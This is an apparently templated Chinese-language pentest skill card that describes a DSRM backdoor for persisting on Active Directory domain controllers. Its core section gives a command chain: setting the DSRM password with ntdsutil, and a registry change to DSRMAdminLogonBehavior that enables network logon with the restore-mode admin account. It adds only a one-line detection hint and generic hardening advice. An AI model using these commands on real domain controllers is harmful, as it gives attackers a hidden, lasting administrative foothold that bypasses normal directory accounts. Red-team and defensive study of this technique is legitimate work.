---
title: "DSRM 目录恢复后门"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "dsrm,目录恢复后门,next-gen,ad,dsrm-backdoor,md,目录恢复后门｜内网ad攻击·持久化阶段｜dsrm,持久化阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/dsrm-backdoor.md"
---

# DSRM 目录恢复后门

> 域：内网AD攻击 · 阶段：持久化 · 难度：高阶
> 定位：DSRM 目录恢复后门（持久化阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「DSRM 目录恢复后门」。域控恢复模式后门：不走目录账号体系。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
ntdsutil 'set dsrm password' 2>/dev/null  # DC 恢复模式密码
reg add HKLM\System\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2
# 检测：4720? No — DSRM 登录事件 4624 LogonType 9+dsrm 标识
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：dsrm-backdoor
- 用 skill_search 检索：内网
- 用 skill_search 检索：持久化
